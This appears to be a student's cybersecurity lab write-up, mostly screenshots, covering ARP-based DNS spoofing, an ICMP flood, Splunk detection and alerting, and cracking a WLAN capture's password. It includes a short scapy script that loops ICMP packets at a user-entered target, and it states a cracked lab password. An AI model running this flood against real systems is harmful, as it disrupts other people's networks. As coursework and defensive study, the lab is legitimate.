# 1. Use the arpspoof tool to perform the following attacks [10 Marks] 
## a. Use ARP packets to perform the DNS spoofing attack. Whatever the 
website the user types, it should navigate to 
http://testphp.vulnweb.com/login.php as a part of the attack.
## b. Use ICMP Packets to perform only DDOS attacks over the victim.

![image](https://github.com/archie-archana/Cyberlabs/assets/140914702/9bbb1a89-a83e-47c5-967d-c9e9943de856)
![image](https://github.com/archie-archana/Cyberlabs/assets/140914702/fa0709d2-d92d-40c5-9d0b-5421cfea1a0b)

![image](https://github.com/archie-archana/Cyberlabs/assets/140914702/db031dcf-9c80-45b2-b977-dd8c35785fe3)
![image](https://github.com/archie-archana/Cyberlabs/assets/140914702/5f9b91d0-8365-447c-8ce7-ee78a11dd384)

![image](https://github.com/archie-archana/Cyberlabs/assets/140914702/769857f6-a563-4a05-822a-ce59ed2dfce2)

DNS spoof

![image](https://github.com/archie-archana/Cyberlabs/assets/140914702/20045283-5ac5-4962-b4b4-54e94d5385ae)

TO perform DDOS attack on victim

from scapy.all import *

# Function to send ICMP packets
def send_icmp_packet(dst_ip):
    icmp_packet = IP(dst=dst_ip)/ICMP()
    send(icmp_packet, loop=True, verbose=False)

# Main function
def main():
    target_ip = input("Enter the target IP address: ")
    while True:
        send_icmp_packet(target_ip)

if __name__ == "__main__":
    main()


![image](https://github.com/archie-archana/Cyberlabs/assets/140914702/10c0f550-a14a-438c-8127-7a971a3e0149)
![image](https://github.com/archie-archana/Cyberlabs/assets/140914702/145e59e0-d42e-499b-83b6-00dd9184ad80)


![image](https://github.com/archie-archana/Cyberlabs/assets/140914702/2af87a2e-c9fd-4f21-b400-d0c7b24a86c4)


# 2. Use Splunk to answer the following questions:
## a. Capture these above attacks using Splunk in an active or passive method. 
Passive method 

![image](https://github.com/archie-archana/Cyberlabs/assets/140914702/d36f8611-8a5c-4b91-9fe3-3effc60dad70)


## b. Identify and Analyse the Indicator of Compromise for the attack.

An Indicator of Compromise (IoC) is any piece of evidence or anomaly that suggests a network intrusion or security breach has occurred. IoCs can take various forms, including:
File Hashes: Hash values of known malicious files or executables found on systems.
IP Addresses: IP addresses associated with malicious activity, such as command and control servers or sources of malicious traffic.
Domain Names: Domain names linked to malicious activities, phishing campaigns, or hosting malicious content.
URLs: URLs used in phishing emails or websites hosting exploit kits or malware payloads.
File Paths: Unusual file paths or directories commonly used by malware for persistence or data exfiltration.
Network Traffic Patterns: Anomalous network traffic, such as unusual spikes in DNS queries, connections to known malicious IP addresses, or unexpected outbound traffic.
System Logs: Suspicious entries in system logs, including failed login attempts, privilege escalations, or unusual system activities.
For DNS Spoofing Attack IOC can be :
DNS Log Analysis and DNS Traffic Analysis
File Hash, Suspicious IP Address and anamoulous Login Activity


## c. Explore and create an Alert for similar attacks in the Future.

![image](https://github.com/archie-archana/Cyberlabs/assets/140914702/4bd4acea-0ac0-4600-bfea-7c1fb7be3f19)

first selecting due to which incident the attack is generated
Select Monitoring tool
Create alerts.
Test the alerts
Fine- Tuning the alert
Document the alert rules which are craftes
Continuous Improvement.

3. Use the given PCAP file to analyse and answer the following questions:
a. Decrypt the traffic by cracking the password using appropriate tools and 
techniques. It is a must to mention briefly your method of cracking the 
password in the documentation. [HINT: password length – 16, Capital 
letter – 2, numerals – 6, It is a repetition of the same word as 
[CyberCyber].

![image](https://github.com/archie-archana/Cyberlabs/assets/140914702/837c235f-83d9-4e9d-951c-d6da715a28c4)

![image](https://github.com/archie-archana/Cyberlabs/assets/140914702/b8bffe2a-4185-45fc-b849-ee1b040813e0)

![Screenshot 2024-03-07 161004](https://github.com/archie-archana/Cyberlabs/assets/140914702/2ccd7689-0b3a-46e2-92b9-a8ecd9b77c4e)


### Password Cracked: Cisco123Cisco123


b. Analyse the decrypted traffic using tools to identify the malicious/suspicious
activity recorded in the WLAN. 


![image](https://github.com/archie-archana/Cyberlabs/assets/140914702/12442124-4f57-45d2-88c0-8747540dfc70)

![image](https://github.com/archie-archana/Cyberlabs/assets/140914702/4f4ed75e-9291-46dc-8df5-79a809587bba)

![image](https://github.com/archie-archana/Cyberlabs/assets/140914702/087553af-f173-416a-82a5-50f406466cab)

![image](https://github.com/archie-archana/Cyberlabs/assets/140914702/42bfee40-9a55-47dd-8ac1-ccf5409004ef)

![image](https://github.com/archie-archana/Cyberlabs/assets/140914702/ef17efc4-b026-4dca-9c01-dad8e469e4c4)


![image](https://github.com/archie-archana/Cyberlabs/assets/140914702/d717a70f-5ea3-4855-a47e-5b48dd6b83e4)

